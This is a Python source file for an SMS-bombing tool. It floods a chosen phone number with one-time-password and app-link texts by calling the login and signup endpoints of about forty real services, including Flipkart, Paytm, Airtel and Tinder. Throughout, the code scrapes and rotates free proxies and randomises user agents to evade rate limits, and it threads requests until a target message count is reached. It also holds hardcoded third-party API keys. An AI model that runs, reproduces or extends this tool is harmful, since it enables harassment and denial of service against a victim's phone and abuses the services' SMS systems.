import json
import random
import requests
import urllib3
import warnings
import time
from threading import Thread, Lock, Event
from concurrent.futures import ThreadPoolExecutor, as_completed
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings()
warnings.filterwarnings("ignore")

# ══════════════════════════════════════════════════════════════════
#   PROXY SCRAPER — scrapes from 6 free sources + tests them
# ══════════════════════════════════════════════════════════════════

# These are all free, no-auth proxy list URLs
PROXY_SOURCES = [
    # ProxyScrape
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
    # ProxyList.geonode.com
    "https://proxylist.geonode.com/api/proxy-list?limit=100&page=1&sort_by=lastChecked&sort_type=desc&protocols=http%2Chttps",
    # raw GitHub lists (community maintained, updated daily)
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
    "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    # proxy-list.download
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=https",
]

TEST_URL     = "http://httpbin.org/ip"   # fast, lightweight test endpoint
TEST_TIMEOUT = 6                          # seconds per proxy test
MIN_POOL     = 10                         # minimum working proxies before bombing starts
MAX_WORKERS  = 60                         # threads for parallel proxy testing


def _scrape_proxies() -> list:
    """Hit all sources, extract ip:port lines, return deduplicated list."""
    raw = set()

    def fetch(url):
        try:
            r = requests.get(url, timeout=10, verify=False)
            if r.status_code != 200:
                return
            # geonode returns JSON, others return plain text
            if "geonode" in url:
                try:
                    data = r.json()
                    for item in data.get("data", []):
                        raw.add(f"{item['ip']}:{item['port']}")
                    return
                except Exception:
                    pass
            # plain text — grab anything that looks like ip:port
            for line in r.text.splitlines():
                line = line.strip()
                if line and ":" in line and not line.startswith("#"):
                    parts = line.split(":")
                    if len(parts) == 2:
                        ip, port = parts
                        if port.isdigit() and 1 <= int(port) <= 65535:
                            raw.add(f"{ip}:{port}")
        except Exception:
            pass

    print(f"[PROXY] Scraping {len(PROXY_SOURCES)} sources...", flush=True)
    threads = [Thread(target=fetch, args=(url,), daemon=True) for url in PROXY_SOURCES]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=12)

    result = list(raw)
    print(f"[PROXY] Scraped {len(result)} raw proxies total", flush=True)
    return result


def _test_proxy(proxy: str) -> str | None:
    """Return proxy string if working, else None."""
    proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
    try:
        r = requests.get(TEST_URL, proxies=proxies, timeout=TEST_TIMEOUT, verify=False)
        if r.status_code == 200:
            return proxy
    except Exception:
        pass
    return None


def build_proxy_pool(min_pool: int = MIN_POOL) -> list:
    """
    Scrape → test in parallel → return list of working proxy strings.
    Keeps testing until min_pool working proxies are found.
    """
    raw_list = _scrape_proxies()
    if not raw_list:
        print("[PROXY] No proxies scraped — will run without proxy", flush=True)
        return []

    random.shuffle(raw_list)
    working = []
    tested  = 0

    print(f"[PROXY] Testing proxies (need {min_pool} working)...", flush=True)

    # Test in chunks of MAX_WORKERS at a time
    chunk_size = MAX_WORKERS
    for i in range(0, len(raw_list), chunk_size):
        chunk = raw_list[i:i + chunk_size]
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
            futures = {ex.submit(_test_proxy, p): p for p in chunk}
            for future in as_completed(futures):
                tested += 1
                result = future.result()
                if result:
                    working.append(result)

        print(f"[PROXY] Tested {min(tested, len(raw_list))}/{len(raw_list)} — "
              f"Working: {len(working)}", flush=True)

        if len(working) >= min_pool:
            break

    if working:
        print(f"[PROXY] ✓ Pool ready: {len(working)} working proxies", flush=True)
    else:
        print("[PROXY] No working proxies found — running direct (no proxy)", flush=True)

    return working


# ══════════════════════════════════════════════════════════════════
#   USER AGENTS
# ══════════════════════════════════════════════════════════════════

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 12; Redmi Note 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/114.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 9; POCOPHONE F1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 8.0.0; SM-G930F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.101 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/114.0",
    "Mozilla/5.0 (Linux; Android 12; moto g82 5G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; vivo V21) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; Redmi K20 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.0.0 Mobile Safari/537.36",
]


def _make_session():
    session = requests.Session()
    retry = Retry(total=1, backoff_factor=0.2, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retry, pool_connections=30, pool_maxsize=100)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session


# ══════════════════════════════════════════════════════════════════
#   BOMBER CLASS
# ══════════════════════════════════════════════════════════════════

class Bomber:

    def __init__(self, user_mobile, number_of_messege, cc="91", use_proxy=True):
        self.user_mobile       = user_mobile
        self.number_of_messege = number_of_messege
        self.cc                = cc
        self.use_proxy         = use_proxy
        self.acceptlanguage    = "en-GB,en-US;q=0.9,en;q=0.8"
        self.counter           = 0
        self.lock              = Lock()
        self.stop_event        = Event()
        self.session           = _make_session()

        # Proxy pool — built fresh at start
        self._pool             = []
        self._pool_lock        = Lock()
        self._pool_index       = 0

    # ──────────────────────────────────────────
    #  PROXY POOL MANAGEMENT
    # ──────────────────────────────────────────

    def _init_proxy_pool(self):
        """Called once before bombing starts."""
        if self.use_proxy:
            self._pool = build_proxy_pool(min_pool=MIN_POOL)
        else:
            self._pool = []

    def _get_proxy(self) -> dict:
        """Round-robin over working proxy pool. Falls back to direct if pool empty."""
        if not self._pool:
            return {}
        with self._pool_lock:
            proxy = self._pool[self._pool_index % len(self._pool)]
            self._pool_index += 1
        return {"http": f"http://{proxy}", "https": f"http://{proxy}"}

    def _remove_proxy(self, proxy_dict: dict):
        """Remove a dead proxy from pool."""
        if not proxy_dict:
            return
        proxy_str = proxy_dict.get("http", "").replace("http://", "")
        with self._pool_lock:
            if proxy_str in self._pool:
                self._pool.remove(proxy_str)

    # ──────────────────────────────────────────
    #  HELPERS
    # ──────────────────────────────────────────

    def getUserAgent(self):
        return random.choice(USER_AGENTS)

    def _h(self, extra=None):
        h = {
            "User-Agent":      self.getUserAgent(),
            "Accept-Language": self.acceptlanguage,
            "DNT":             "1",
            "Accept":          "*/*",
        }
        if extra:
            h.update(extra)
        return h

    def _checkinternet(self):
        try:
            requests.get("https://www.google.com", timeout=5)
            return True
        except Exception:
            print("[!] No internet connection")
            return False

    def _increment(self, name):
        with self.lock:
            if self.counter < self.number_of_messege:
                self.counter += 1
                print(f"[+] [{name}] ✓  Sent: {self.counter}/{self.number_of_messege}", flush=True)
                if self.counter >= self.number_of_messege:
                    self.stop_event.set()

    def _done(self):
        return self.stop_event.is_set()

    def _post(self, url, proxy, **kwargs):
        """POST with proxy fallback — removes dead proxy on failure."""
        try:
            return self.session.post(url, proxies=proxy, timeout=10, verify=False, **kwargs)
        except Exception:
            self._remove_proxy(proxy)
            # retry direct
            try:
                return self.session.post(url, timeout=10, verify=False, **kwargs)
            except Exception:
                return None

    def _get(self, url, proxy, **kwargs):
        """GET with proxy fallback."""
        try:
            return self.session.get(url, proxies=proxy, timeout=10, verify=False, **kwargs)
        except Exception:
            self._remove_proxy(proxy)
            try:
                return self.session.get(url, timeout=10, verify=False, **kwargs)
            except Exception:
                return None

    # ══════════════════════════════════════════
    #   API METHODS
    # ══════════════════════════════════════════

    def flipkart(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://rome.api.flipkart.com/api/7/user/otp/generate", proxy,
            data=json.dumps({"loginId": "+91" + self.user_mobile}),
            headers=self._h({
                "Content-Type": "application/json",
                "Origin": "https://www.flipkart.com",
                "Referer": "https://www.flipkart.com/",
                "X-user-agent": self.getUserAgent() + " FKUA/website/42/website/Desktop"
            })
        )
        return r is not None and r.status_code == 200

    def flipkart2(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.flipkart.com/api/5/user/otp/generate", proxy,
            data={"loginId": "+" + self.cc + self.user_mobile},
            headers=self._h({
                "X-user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:66.0) Gecko/20100101 Firefox/66.0 FKUA/website/41/website/Desktop",
                "Origin": "https://www.flipkart.com",
                "Content-Type": "application/x-www-form-urlencoded",
            })
        )
        return r is not None and "emailMask" in r.text

    def confirmtkt(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://securedapi.confirmtkt.com/api/platform/registerOutput", proxy,
            params={"mobileNumber": self.user_mobile, "newOtp": "true"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def lenskart(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.lenskart.com/v2/customers/sendOtp", proxy,
            data=json.dumps({"telephone": self.user_mobile}),
            headers=self._h({
                "content-type": "application/json;charset=UTF-8",
                "origin": "https://www.lenskart.com",
                "referer": "https://www.lenskart.com/",
                "x-api-client": "desktop",
            })
        )
        return r is not None and r.status_code == 200

    def justdial(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.justdial.com/functions/whatsappverification.php", proxy,
            data="mob=" + self.user_mobile + "&vcode=&rsend=0&name=deV",
            headers=self._h({
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": "https://www.justdial.com",
                "referer": "https://www.justdial.com/",
                "x-requested-with": "XMLHttpRequest",
            })
        )
        return r is not None and r.status_code == 200

    def justdial2(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://t.justdial.com/api/india_api_write/18july2018/sendvcode.php", proxy,
            params={"mobile": self.user_mobile},
            headers=self._h()
        )
        return r is not None and "sent" in r.text.lower()

    def indialends(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://indialends.com/internal/a/otp.ashx", proxy,
            data="log_mode=1&ctrl=" + self.user_mobile,
            headers=self._h({
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://www.indialends.com",
                "referer": "https://www.indialends.com/",
                "x-requested-with": "XMLHttpRequest",
            })
        )
        return r is not None and r.status_code == 200

    def apollopharmacy(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.apollopharmacy.in/sociallogin/mobile/sendotp", proxy,
            data="mobile=" + self.user_mobile,
            headers=self._h({
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": "https://www.apollopharmacy.in",
                "referer": "https://www.apollopharmacy.in/",
                "x-requested-with": "XMLHttpRequest",
            })
        )
        return r is not None and r.status_code == 200

    def magicbricks(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://accounts.magicbricks.com/userauth/api/validate-mobile", proxy,
            data="ubimobile=" + self.user_mobile,
            headers=self._h({
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": "https://accounts.magicbricks.com",
                "referer": "https://accounts.magicbricks.com/userauth/login",
                "x-requested-with": "XMLHttpRequest"
            })
        )
        return r is not None and r.status_code == 200

    def ajio(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://login.web.ajio.com/api/auth/generateLoginOTP", proxy,
            data=json.dumps({"mobileNumber": self.user_mobile}),
            headers=self._h({
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://www.ajio.com",
                "referer": "https://www.ajio.com/",
            })
        )
        try:
            return r is not None and r.json().get("success", False)
        except Exception:
            return False

    def ajio2(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://login.web.ajio.com/api/auth/signupSendOTP", proxy,
            data=json.dumps({
                "firstName": "xxps", "login": "noreply@gmail.com",
                "password": "QASpw@1s", "genderType": "Male",
                "mobileNumber": self.user_mobile, "requestType": "SENDOTP"
            }),
            headers=self._h({
                "accept": "application/json",
                "content-type": "application/json"
            })
        )
        return r is not None and r.status_code == 200

    def mylescars(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.mylescars.com/usermanagements/chkContact", proxy,
            data="contactNo=" + self.user_mobile,
            headers=self._h({
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": "https://www.mylescars.com",
                "referer": "https://www.mylescars.com/",
                "x-requested-with": "XMLHttpRequest"
            })
        )
        return r is not None and r.status_code == 200

    def unacademy(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://unacademy.com/api/v1/user/get_app_link/", proxy,
            data=json.dumps({"phone": self.user_mobile}),
            headers=self._h({
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://unacademy.com",
                "referer": "https://unacademy.com",
            })
        )
        return r is not None and r.status_code == 200

    def snapdeal(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.snapdeal.com/sendOTP", proxy,
            data="emailId=&mobileNumber=" + self.user_mobile + "&purpose=LOGIN_WITH_MOBILE_OTP",
            headers=self._h({
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://www.snapdeal.com",
                "referer": "https://www.snapdeal.com/iframeLogin",
                "X-Requested-With": "XMLHttpRequest"
            })
        )
        try:
            return r is not None and r.json().get("status") != "fail"
        except Exception:
            return False

    def jiomart(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://www.jiomart.com/mst/rest/v1/id/details/" + self.user_mobile, proxy,
            headers=self._h({
                "accept": "application/json, text/plain,*/*",
                "referer": "https://www.jiomart.com/customer/account/login"
            })
        )
        return r is not None and r.status_code in (200, 400)

    def allensolly(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.allensolly.com/capillarylogin/validateMobileOrEMail", proxy,
            data={"mobileoremail": self.user_mobile, "name": "markluther"},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def housing(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://login.housing.com/api/v2/send-otp", proxy,
            data={"phone": self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def porter(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://porter.in/restservice/send_app_link_sms", proxy,
            data={"phone": self.user_mobile, "referrer_string": "", "brand": "porter"},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def nnnow(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.nnnow.com/d/api/appDownloadLink", proxy,
            data={"mobileNumber": self.user_mobile},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def happyeasygo(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://www.happyeasygo.com/heg_api/user/sendRegisterOTP.do", proxy,
            params={"phone": "91%20" + self.user_mobile},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def treebo(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.treebo.com/api/v2/auth/login/otp/", proxy,
            data={"phone_number": self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def airtel(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://www.airtel.in/referral-api/core/notify", proxy,
            params={"messageId": "map", "rtn": self.user_mobile},
            headers=self._h()
        )
        return r is not None and "success" in r.text.lower()

    def pharmeasy(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://pharmeasy.in/api/auth/requestOTP", proxy,
            json={"contactNumber": self.user_mobile},
            headers=self._h({"Content-Type": "application/json"})
        )
        return r is not None and r.status_code == 200

    def grofers(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://grofers.com/v2/accounts/", proxy,
            data={"user_phone": self.user_mobile},
            headers=self._h({
                "auth_key": "3f0b81a721b2c430b145ecb80cfdf51b170bf96135574e7ab7c577d24c45dbd7"
            })
        )
        return r is not None and r.status_code == 200

    def dream11(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.dream11.com/sendsmslink", proxy,
            data={"siteId": "1", "mobileNum": self.user_mobile, "appType": "androidfull"},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def cashify(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://www.cashify.in/api/cu01/v1/app-link", proxy,
            params={"mn": self.user_mobile},
            headers=self._h()
        )
        return r is not None and "successfully" in r.text.lower()

    def paytm(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://commonfront.paytm.com/v4/api/sendsms", proxy,
            data={"phone": self.user_mobile, "guid": "2952fa812660c58dc160ca6c9894221d"},
            headers=self._h()
        )
        return r is not None and r.status_code in (200, 202)

    def kfc(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin", proxy,
            json={"AuthorizedFor": "3", "phoneNumber": self.user_mobile, "Resend": "false"},
            headers=self._h({"Referer": "https://online.kfc.co.in/login"})
        )
        return r is not None and r.status_code == 200

    def redbus(self):
        proxy = self._get_proxy()
        r = self._get(
            "https://m.redbus.in/api/getOtp", proxy,
            params={"number": self.user_mobile, "cc": self.cc, "whatsAppOpted": "false"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def newtonschool(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://my.newtonschool.co/api/v1/user/otp/", proxy,
            params={"registration": "true"},
            data={"phone": "+" + self.cc + self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def tinder(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.gotinder.com/v2/auth/sms/send", proxy,
            params={"auth_type": "sms", "locale": "en"},
            data={"phone_number": "+" + self.cc + self.user_mobile},
            headers=self._h({"Content-Type": "application/x-www-form-urlencoded"})
        )
        return r is not None and r.status_code == 200

    def qlean(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://qlean.ru/clients-api/v2/sms_codes/auth/request_code", proxy,
            data={"phone": self.cc + self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def mailru(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://cloud.mail.ru/api/v2/notify/applink", proxy,
            data={"phone": "+" + self.cc + self.user_mobile,
                  "api": "2", "email": "email", "x-email": "x-email"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def icq(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.icq.com/smsreg/requestPhoneValidation.php", proxy,
            data={"msisdn": self.cc + self.user_mobile, "locale": "en",
                  "k": "ic1rtwz1s1Hj1O0r", "r": "45559"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def ivi(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.ivi.ru/mobileapi/user/register/phone/v6", proxy,
            data={"phone": self.cc + self.user_mobile},
            headers=self._h()
        )
        return r is not None and "true" in r.text.lower()

    def youla(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://youla.ru/web-api/auth/request_code", proxy,
            data={"phone": "+" + self.cc + self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def delitime(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://api.delitime.ru/api/v2/signup", proxy,
            data={"SignupForm[username]": self.cc + self.user_mobile,
                  "SignupForm[device_type]": "3"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def frotels(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.frotels.com/appsendsms.php", proxy,
            data={"mobno": self.user_mobile},
            headers=self._h()
        )
        return r is not None and "sent" in r.text.lower()

    def gapoon(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://www.gapoon.com/userSignup", proxy,
            data={"mobile": self.user_mobile, "email": "noreply@gmail.com", "name": "LexLuthor"},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    def cityflo(self):
        proxy = self._get_proxy()
        r = self._post(
            "https://cityflo.com/website-app-download-link-sms/", proxy,
            data={"mobile_number": self.user_mobile},
            headers=self._h()
        )
        return r is not None and r.status_code == 200

    # ══════════════════════════════════════════
    #   BOMBING ENGINE
    # ══════════════════════════════════════════

    def _get_all_methods(self):
        return [
            ("flipkart",       self.flipkart),
            ("flipkart2",      self.flipkart2),
            ("confirmtkt",     self.confirmtkt),
            ("lenskart",       self.lenskart),
            ("justdial",       self.justdial),
            ("justdial2",      self.justdial2),
            ("indialends",     self.indialends),
            ("apollopharmacy", self.apollopharmacy),
            ("magicbricks",    self.magicbricks),
            ("ajio",           self.ajio),
            ("ajio2",          self.ajio2),
            ("mylescars",      self.mylescars),
            ("unacademy",      self.unacademy),
            ("snapdeal",       self.snapdeal),
            ("jiomart",        self.jiomart),
            ("allensolly",     self.allensolly),
            ("housing",        self.housing),
            ("porter",         self.porter),
            ("nnnow",          self.nnnow),
            ("happyeasygo",    self.happyeasygo),
            ("treebo",         self.treebo),
            ("airtel",         self.airtel),
            ("pharmeasy",      self.pharmeasy),
            ("grofers",        self.grofers),
            ("dream11",        self.dream11),
            ("cashify",        self.cashify),
            ("paytm",          self.paytm),
            ("kfc",            self.kfc),
            ("redbus",         self.redbus),
            ("newtonschool",   self.newtonschool),
            ("tinder",         self.tinder),
            ("qlean",          self.qlean),
            ("mailru",         self.mailru),
            ("icq",            self.icq),
            ("ivi",            self.ivi),
            ("youla",          self.youla),
            ("delitime",       self.delitime),
            ("frotels",        self.frotels),
            ("gapoon",         self.gapoon),
            ("cityflo",        self.cityflo),
        ]

    def _run(self, name, method):
        if self._done():
            return
        try:
            if method():
                self._increment(name)
        except Exception:
            pass

    def startBombing(self):
        if not self._checkinternet():
            return

        # ── Step 1: Build proxy pool ───────────────────────────
        self._init_proxy_pool()

        methods = self._get_all_methods()
        pool_info = f"{len(self._pool)} proxies" if self._pool else "direct (no proxy)"

        print(f"\n{'═'*45}")
        print(f"  Target  : {self.user_mobile}")
        print(f"  Goal    : {self.number_of_messege} SMS")
        print(f"  APIs    : {len(methods)}")
        print(f"  Proxy   : {pool_info}")
        print(f"{'═'*45}\n")

        # ── Step 2: Bomb ───────────────────────────────────────
        while not self._done():
            random.shuffle(methods)
            threads = []
            for name, method in methods:
                if self._done():
                    break
                t = Thread(target=self._run, args=(name, method), daemon=True)
                threads.append(t)
                t.start()
            for t in threads:
                t.join(timeout=15)

        print(f"\n{'═'*45}")
        print(f"  [✓] Done! SMS Sent: {self.counter}/{self.number_of_messege}")
        print(f"{'═'*45}\n")
